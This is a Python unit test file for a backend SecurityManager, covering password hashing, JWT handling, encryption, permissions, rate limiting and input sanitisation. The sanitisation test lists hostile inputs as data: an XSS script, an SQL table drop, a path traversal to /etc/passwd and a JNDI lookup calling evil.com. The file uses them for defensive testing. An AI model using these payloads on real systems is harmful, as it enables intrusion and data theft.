"""Unit tests for SecurityManager."""

import pytest
import jwt
from datetime import datetime, timedelta
from unittest.mock import Mock, patch, MagicMock

from backend.core.security import SecurityManager
from backend.core.config import Config


class TestSecurityManager:
    """Test cases for SecurityManager."""

    @pytest.fixture
    def security_manager(self, test_config):
        """Create SecurityManager instance for testing."""
        return SecurityManager(test_config)

    def test_initialization(self, security_manager, test_config):
        """Test SecurityManager initialization."""
        assert security_manager.config == test_config
        assert security_manager.jwt_secret == test_config.JWT_SECRET_KEY
        assert security_manager.encryption_key == test_config.ENCRYPTION_KEY

    def test_hash_password(self, security_manager):
        """Test password hashing."""
        password = "test_password_123"
        hashed = security_manager.hash_password(password)
        
        assert hashed != password
        assert len(hashed) > 50  # bcrypt hashes are typically 60 chars
        assert hashed.startswith('$2b$')

    def test_verify_password(self, security_manager):
        """Test password verification."""
        password = "test_password_123"
        hashed = security_manager.hash_password(password)
        
        assert security_manager.verify_password(password, hashed) is True
        assert security_manager.verify_password("wrong_password", hashed) is False

    def test_generate_jwt_token(self, security_manager, mock_user):
        """Test JWT token generation."""
        token = security_manager.generate_jwt_token(mock_user)
        
        assert isinstance(token, str)
        assert len(token) > 100  # JWT tokens are typically long
        
        # Decode and verify token
        decoded = jwt.decode(
            token, 
            security_manager.jwt_secret, 
            algorithms=['HS256']
        )
        
        assert decoded['user_id'] == mock_user['id']
        assert decoded['username'] == mock_user['username']
        assert decoded['role'] == mock_user['role']
        assert 'exp' in decoded
        assert 'iat' in decoded

    def test_verify_jwt_token(self, security_manager, mock_user):
        """Test JWT token verification."""
        token = security_manager.generate_jwt_token(mock_user)
        decoded = security_manager.verify_jwt_token(token)
        
        assert decoded['user_id'] == mock_user['id']
        assert decoded['username'] == mock_user['username']
        assert decoded['role'] == mock_user['role']

    def test_verify_expired_jwt_token(self, security_manager, mock_user):
        """Test verification of expired JWT token."""
        # Create token with past expiration
        payload = {
            'user_id': mock_user['id'],
            'username': mock_user['username'],
            'role': mock_user['role'],
            'exp': datetime.utcnow() - timedelta(hours=1),
            'iat': datetime.utcnow() - timedelta(hours=2)
        }
        
        token = jwt.encode(payload, security_manager.jwt_secret, algorithm='HS256')
        
        with pytest.raises(jwt.ExpiredSignatureError):
            security_manager.verify_jwt_token(token)

    def test_verify_invalid_jwt_token(self, security_manager):
        """Test verification of invalid JWT token."""
        invalid_token = "invalid.jwt.token"
        
        with pytest.raises(jwt.InvalidTokenError):
            security_manager.verify_jwt_token(invalid_token)

    def test_encrypt_data(self, security_manager):
        """Test data encryption."""
        data = "sensitive_data_123"
        encrypted = security_manager.encrypt_data(data)
        
        assert encrypted != data
        assert isinstance(encrypted, str)
        assert len(encrypted) > len(data)

    def test_decrypt_data(self, security_manager):
        """Test data decryption."""
        data = "sensitive_data_123"
        encrypted = security_manager.encrypt_data(data)
        decrypted = security_manager.decrypt_data(encrypted)
        
        assert decrypted == data

    def test_encrypt_decrypt_complex_data(self, security_manager):
        """Test encryption/decryption of complex data structures."""
        data = {
            "api_key": "secret_key_123",
            "credentials": {
                "username": "user",
                "password": "pass"
            },
            "tokens": ["token1", "token2"]
        }
        
        encrypted = security_manager.encrypt_data(data)
        decrypted = security_manager.decrypt_data(encrypted)
        
        assert decrypted == data

    def test_generate_api_key(self, security_manager):
        """Test API key generation."""
        api_key = security_manager.generate_api_key()
        
        assert isinstance(api_key, str)
        assert len(api_key) >= 32
        
        # Generate another key to ensure uniqueness
        api_key2 = security_manager.generate_api_key()
        assert api_key != api_key2

    def test_validate_api_key_format(self, security_manager):
        """Test API key format validation."""
        valid_key = security_manager.generate_api_key()
        assert security_manager.validate_api_key_format(valid_key) is True
        
        invalid_keys = [
            "short",
            "contains spaces",
            "contains@special#chars",
            "",
            None
        ]
        
        for invalid_key in invalid_keys:
            assert security_manager.validate_api_key_format(invalid_key) is False

    def test_generate_session_token(self, security_manager):
        """Test session token generation."""
        token = security_manager.generate_session_token()
        
        assert isinstance(token, str)
        assert len(token) >= 32
        
        # Ensure uniqueness
        token2 = security_manager.generate_session_token()
        assert token != token2

    def test_check_permission(self, security_manager, mock_user, mock_admin_user):
        """Test permission checking."""
        # Regular user permissions
        assert security_manager.check_permission(mock_user, "read") is True
        assert security_manager.check_permission(mock_user, "write") is True
        assert security_manager.check_permission(mock_user, "admin") is False
        assert security_manager.check_permission(mock_user, "delete") is False
        
        # Admin user permissions
        assert security_manager.check_permission(mock_admin_user, "read") is True
        assert security_manager.check_permission(mock_admin_user, "write") is True
        assert security_manager.check_permission(mock_admin_user, "admin") is True
        assert security_manager.check_permission(mock_admin_user, "delete") is True

    def test_check_role_permission(self, security_manager):
        """Test role-based permission checking."""
        assert security_manager.check_role_permission("admin", "delete") is True
        assert security_manager.check_role_permission("user", "delete") is False
        assert security_manager.check_role_permission("user", "read") is True
        assert security_manager.check_role_permission("guest", "write") is False

    def test_sanitize_input(self, security_manager):
        """Test input sanitization."""
        dangerous_inputs = [
            "<script>alert('xss')</script>",
            "'; DROP TABLE users; --",
            "../../../etc/passwd",
            "${jndi:ldap://evil.com/a}"
        ]
        
        for dangerous_input in dangerous_inputs:
            sanitized = security_manager.sanitize_input(dangerous_input)
            assert "<script>" not in sanitized
            assert "DROP TABLE" not in sanitized
            assert "../" not in sanitized
            assert "${jndi:" not in sanitized

    def test_validate_email(self, security_manager):
        """Test email validation."""
        valid_emails = [
            "user@example.com",
            "test.email+tag@domain.co.uk",
            "user123@test-domain.org"
        ]
        
        invalid_emails = [
            "invalid-email",
            "@domain.com",
            "user@",
            "user..double.dot@domain.com",
            "user@domain"
        ]
        
        for email in valid_emails:
            assert security_manager.validate_email(email) is True
        
        for email in invalid_emails:
            assert security_manager.validate_email(email) is False

    def test_rate_limit_check(self, security_manager):
        """Test rate limiting functionality."""
        user_id = "test_user_123"
        action = "api_call"
        
        # First few calls should be allowed
        for i in range(5):
            assert security_manager.check_rate_limit(user_id, action) is True
        
        # Mock rate limit exceeded
        with patch.object(security_manager, '_get_rate_limit_count', return_value=100):
            assert security_manager.check_rate_limit(user_id, action) is False

    def test_audit_log_creation(self, security_manager, mock_user):
        """Test audit log creation."""
        with patch.object(security_manager, 'audit_logger') as mock_logger:
            security_manager.log_security_event(
                user_id=mock_user['id'],
                event_type="login",
                details={"ip_address": "192.168.1.1"}
            )
            
            mock_logger.log_event.assert_called_once()
            call_args = mock_logger.log_event.call_args[1]
            assert call_args['user_id'] == mock_user['id']
            assert call_args['event_type'] == "login"
            assert call_args['details']['ip_address'] == "192.168.1.1"

    def test_password_strength_validation(self, security_manager):
        """Test password strength validation."""
        strong_passwords = [
            "StrongP@ssw0rd123",
            "C0mpl3x!P@ssw0rd",
            "MyS3cur3P@ssw0rd!"
        ]
        
        weak_passwords = [
            "password",
            "123456",
            "abc123",
            "Password",  # No special chars or numbers
            "pass"  # Too short
        ]
        
        for password in strong_passwords:
            assert security_manager.validate_password_strength(password) is True
        
        for password in weak_passwords:
            assert security_manager.validate_password_strength(password) is False

    def test_secure_random_generation(self, security_manager):
        """Test secure random number/string generation."""
        # Test random string generation
        random_str1 = security_manager.generate_secure_random_string(32)
        random_str2 = security_manager.generate_secure_random_string(32)
        
        assert len(random_str1) == 32
        assert len(random_str2) == 32
        assert random_str1 != random_str2
        
        # Test random number generation
        random_num1 = security_manager.generate_secure_random_number(1000, 9999)
        random_num2 = security_manager.generate_secure_random_number(1000, 9999)
        
        assert 1000 <= random_num1 <= 9999
        assert 1000 <= random_num2 <= 9999
        # Note: numbers might be the same, but that's statistically unlikely

    @pytest.mark.asyncio
    async def test_async_operations(self, security_manager, mock_user):
        """Test asynchronous security operations."""
        # Test async token validation
        token = security_manager.generate_jwt_token(mock_user)
        decoded = await security_manager.verify_jwt_token_async(token)
        
        assert decoded['user_id'] == mock_user['id']
        
        # Test async permission check
        has_permission = await security_manager.check_permission_async(
            mock_user, "read"
        )
        assert has_permission is True